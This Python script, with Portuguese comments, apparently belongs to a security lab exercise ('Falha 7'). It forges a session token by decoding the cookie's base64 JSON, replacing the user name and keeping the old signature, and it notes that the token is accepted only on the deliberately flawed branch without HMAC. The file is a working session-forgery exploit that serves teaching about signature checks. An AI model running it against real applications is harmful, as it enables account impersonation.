"""Falha 7: troca o usuário dentro de um token de sessão e mantém a assinatura antiga.

Com HMAC o app rejeita o token forjado; na branch da falha (sem HMAC) ele aceita.
Uso: python3 falha7_token.py "<valor do cookie sessao>" outro_usuario
"""
import base64
import json
import sys

# O cookie vem entre aspas porque o base64 termina em "="
token, novo_usuario = sys.argv[1].strip('"'), sys.argv[2]
corpo, assinatura = token.split(".")

dados = json.loads(base64.urlsafe_b64decode(corpo))
print("Token original:", dados)
dados["usuario"] = novo_usuario

corpo_forjado = base64.urlsafe_b64encode(json.dumps(dados).encode()).decode()
print("Token forjado: ", f"{corpo_forjado}.{assinatura}")
